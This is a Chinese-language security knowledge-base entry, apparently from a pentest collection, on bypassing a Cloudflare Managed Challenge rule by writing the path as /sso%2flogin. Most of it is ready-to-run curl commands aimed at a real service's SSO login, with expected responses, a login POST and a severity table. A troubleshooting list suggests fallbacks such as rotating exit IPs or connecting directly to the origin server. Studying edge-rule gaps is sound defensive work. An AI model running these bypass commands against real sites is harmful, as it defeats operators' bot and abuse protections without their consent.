# Cloudflare Managed Challenge：规则按「字面路径」匹配 → %2f 就地绕过

## 原理
- CF 的 Managed Challenge / WAF 规则若用**字面 URL 路径**配置（如针对 `/sso/login`），
  匹配的是请求行里的原始串，不做百分号解码后的归一匹配。
- 请求 `/sso%2flogin` 在边缘 ≠ `/sso/login` → 规则失配，不下发挑战。
- 源站 nginx + PHP-FPM 解码 `%2f` 后仍按 `/sso/login` 路由 → 返回真实页面。
- 与「acme-challenge 前缀放行 + `..%2f` 穿越」的区别：**不需要任何前缀白名单，也不需要穿越**，
  只改目标路径自身一个 `/` 即可。与「限速规则字面匹配绕过」是同一原语，但作用于 challenge 规则本身。

## 前置
- 目标主机该路径裸访问返回 `403` + `cf-mitigated: challenge`。
- 源站框架/网关会对路径做百分号解码后再路由（nginx、Apache、IIS、PHP-FPM、Java 容器普遍如此）。
- 客户端必须保留原始编码：`curl --path-as-is`。

## 复现步骤（以 member.<root> /sso/login 为例）

```bash
H='https://member.<root>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 基线：挑战在位
curl -sS --path-as-is -A "$UA" -D - -o /dev/null "$H/sso/login"
#   期望 HTTP/2 403，cf-mitigated: challenge，5615B 左右 "Just a moment..."

# 1) 就地 %2f：绕过
curl -sS --path-as-is -A "$UA" -D - "$H/sso%2flogin" -o login.html
#   期望 HTTP/2 200，90718B，<title>SEAGM Membership System</title>
#        set-cookie: seagm_store_id=...; domain=.seagm.com
#        form action="/sso/login/do?origin=..."

# 2) 变体复核（判定"字面精确匹配"的核心对照）
curl -sS --path-as-is -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$H/sso%2Flogin"   # 200 90718
curl -sS --path-as-is -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$H/sso/login/"    # 200 90698
curl -sS --path-as-is -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$H//sso/login"    # 403 5615（仍被挑战）

# 3) 业务层对照：证明绕过仅限边缘，不产生认证/校验绕过
curl -sS --path-as-is -A "$UA" -D - -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://member.<root>/sso/login' \
  --data 'email=artxprobe1%40example.invalid&password=zzq9k2m4' \
  "$H/sso%2flogin%2fdo"
#   期望 200，253B：[{"selector":"#login_btw",...},{"selector":"jQuery","alert":[["Page outdated"...]]}]
#   与明文路径 POST 的响应逐字节一致 → 说明 csrf/referer/限频照常生效
```

## 判据
| 观察 | 判定 |
|---|---|
| 明文路径 403 + `cf-mitigated: challenge` | challenge 规则覆盖该路径 |
| `%2f` / `%2F` / 尾斜杠 → 200 + 真实业务页面、无 cf-mitigated | 边缘规则被字面匹配绕过 |
| `//path` 仍 403 | 规则确为字面精确匹配（排除"本来没规则"） |
| 编码路径 POST 得到与明文**相同**的业务拒答（csrf/referer/限频） | 仅绕过边缘门禁，**不构成认证绕过** → 低危 |
| 编码路径 POST 绕过 csrf/referer 或直接登录成功 | 应用层归一化缺口，可提级 |

## 常见失败原因
- 忘 `--path-as-is`：curl/浏览器先归一化，实际发出的是 `/sso/login` → 仍 403。
- 经代理：边缘按代理出口重新判定，或用代理改写了路径 → 假阴性/假阳性。用 `--noproxy '*'` 或明确记录出口。
- 目标 zone 开了 Normalize URL / 规则改用正则或参数匹配 → `%2f` 也 403，本手法失效。
- 规则是主机级（任意路径都 403）：本手法无用，换出口 IP 轮换、源站 IP 直连或双信道旁路。
- 只测一条路径就下结论：同 zone 其它按路径配置的规则（登录/注册/后台/API）需逐条验证。

## 关联
- 同主机另一条独立绕过面（需要 acme 前缀白名单 + 目录穿越）：
  `kb:cf-managed-challenge-acme-prefix-encoded-traversal-bypass`（id 27945）
  —— 该条走 `/.well-known/acme-challenge/..%2f..%2fsso%2flogin`，本条目走 `%2f` 就地改写；两条可互为备份。
- 同一原语作用于**速率限制**规则：`kb:cloudflare-ratelimit-literal-path-pct2f-encoding-bypass-sail`（id 44234）
  —— 证明"CF 规则按字面路径匹配"是跨规则类型的通用缺口。
- 同主机 `/sso/login/do` 应用层验证问题：`kb:seagm-member-sso-recaptcha-conditional-enforcement-login-aut`（id 34998）。